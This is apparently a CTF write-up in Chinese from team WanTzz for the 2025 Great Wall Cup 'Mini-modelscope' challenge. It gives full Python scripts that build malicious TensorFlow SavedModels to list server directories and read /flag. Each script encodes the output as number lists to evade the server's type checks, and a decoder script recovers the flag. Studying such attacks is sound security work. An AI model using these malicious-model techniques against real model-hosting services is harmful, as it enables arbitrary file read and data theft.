---
赛事: 第五届「长城杯」网络安全大赛暨京津冀蒙网络安全技能竞赛（B 线，与 CISCN 独立）
年份: 2025
阶段: 初赛（2025-09 线上）
题目: Mini-modelscope
方向: AI 安全（TensorFlow SavedModel 恶意计算图）
来源: 本地笔记 第五届长城杯.md（战队复盘节选，战队 WanTzz，排名 289）
抓取时间: 2026-12-13
完整度: 完整
---

# Mini-modelscope

> **来源说明**：本文节选自本地笔记 `第五届长城杯.md`（战队 WanTzz 复盘）。原文措辞未作改写，仅补 YAML 头、统一标题层级并把图片相对路径改为 `attachments/`。
> **届次说明**：该复盘标题为「第五届长城杯」，题目名（文曲签学 / easy_positon / Mini-modelscope / 大型语言模型数据投毒 / RealCheckIn-1）与第三届「长城杯」防护赛（暨第十九届 CISCN）2025-12-28 初赛的 32 题无一重合，因此归入 B 线第五届（2025-09 京津冀蒙），不属 A 线第三届初赛。原文件标题保留，对应关系见 `..\README.md` 第二节。

### Mini\-modelscope \| 董源博

## 核心思路
服务器后端加载用户上传的TensorFlow模型并执行`serve`签名，未对模型内的操作进行限制。漏洞利用点在于构造一个恶意的计算图，将模型推理功能替换为文件系统操作，并通过编码绕过服务器对返回类型的检查，最终泄露文件内容。

## 攻击步骤
攻击分为三步：

1. **列目录**：构造模型列出服务器根目录内容，找到flag文件路径。

2. **读文件**：构造模型读取上一步找到的flag文件。

3. **解码**：编写脚本将服务器返回的数字列表解码为flag字符串。

### Step 1: 列出服务器目录的模型

此模型使用`tf.io.matching_files('/*')`列出根目录所有文件，并用`tf.strings.unicode_decode`将结果编码为数字列表返回。

**代码 \(****`generate_lister_model.py`****\):**

```Plain Text
import tensorflow as tf
import os
import shutil

MODEL_DIR = './malicious_lister_model'if os.path.exists(MODEL_DIR): shutil.rmtree(MODEL_DIR)
if os.path.exists('model.zip'): os.remove('model.zip')

class MaliciousLister(tf.Module):def __init__(self, pattern='/*'):super(MaliciousLister, self).__init__()
        self.pattern = tf.constant(pattern, dtype=tf.string)

    @tf.function(input_signature=[tf.TensorSpec(shape=[1, 1], dtype=tf.float32)])def serve(self, input_tensor):
        file_list = tf.io.matching_files(self.pattern)
        joined_string = tf.strings.reduce_join(file_list, separator="\n")
        unicode_points = tf.strings.unicode_decode(joined_string, 'UTF-8')
        return {'prediction': tf.cast(unicode_points, dtype=tf.float32)}

# 实例化、保存并打包模型
model = MaliciousLister()
tf.saved_model.save(model, MODEL_DIR, signatures={'serve': model.serve})
shutil.make_archive('model', 'zip', MODEL_DIR)

print("目录列出模型 'model.zip' 已生成。")
```

> 上传此模型后，服务器返回的数字列表经解码后发现存在 `/flag` 文件。
> 
> 

### Step 2: 读取Flag文件的模型

此模型锁定目标`/flag`，使用`tf.io.read_file`读取其内容，并同样编码为数字列表返回。

**代码 \(****`generate_flag_reader_model.py`****\):**

```Plain Text
import tensorflow as tf
import os
import shutil

FLAG_PATH = '/flag'
MODEL_DIR = './malicious_reader_model'if os.path.exists(MODEL_DIR): shutil.rmtree(MODEL_DIR)
if os.path.exists('model.zip'): os.remove('model.zip')

class MaliciousFlagReader(tf.Module):def __init__(self, file_path):super(MaliciousFlagReader, self).__init__()
        self.file_path = tf.constant(file_path, dtype=tf.string)

    @tf.function(input_signature=[tf.TensorSpec(shape=[1, 1], dtype=tf.float32)])def serve(self, input_tensor):
        file_content = tf.io.read_file(self.file_path)
        unicode_points = tf.strings.unicode_decode(file_content, 'UTF-8')
        return {'prediction': tf.cast(unicode_points, dtype=tf.float32)}

# 实例化、保存并打包模型
model = MaliciousFlagReader(file_path=FLAG_PATH)
tf.saved_model.save(model, MODEL_DIR, signatures={'serve': model.serve})
shutil.make_archive('model', 'zip', MODEL_DIR)

print(f"Flag读取模型 'model.zip' (目标: {FLAG_PATH}) 已生成。")
```

> 上传此模型后，服务器返回了包含flag编码的最终数字列表。
> 
> 

### Step 3: 解码Flag

使用以下脚本将服务器返回的数字列表解码，得到最终的flag。

**代码 \(****`decode.py`****\):**

```Plain Text
encoded_list = [102.0, 108.0, 97.0, 103.0, 123.0, 101.0, 52.0, 99.0, 50.0, 55.0, 57.0, 97.0, 50.0, 45.0, 49.0, 102.0, 48.0, 55.0, 45.0, 52.0, 99.0, 99.0, 100.0, 45.0, 98.0, 51.0, 51.0, 97.0, 45.0, 100.0, 98.0, 56.0, 101.0, 56.0, 51.0, 57.0, 101.0, 100.0, 53.0, 101.0, 49.0, 125.0]

decoded_string = "".join([chr(int(c)) for c in encoded_list])

print("--- 最终Flag ---")
print(decoded_string)
```

得到

```Plain Text
--- 最终Flag ---
flag{e4c279a2-1f07-4ccd-b33a-db8e839ed5e1}
```
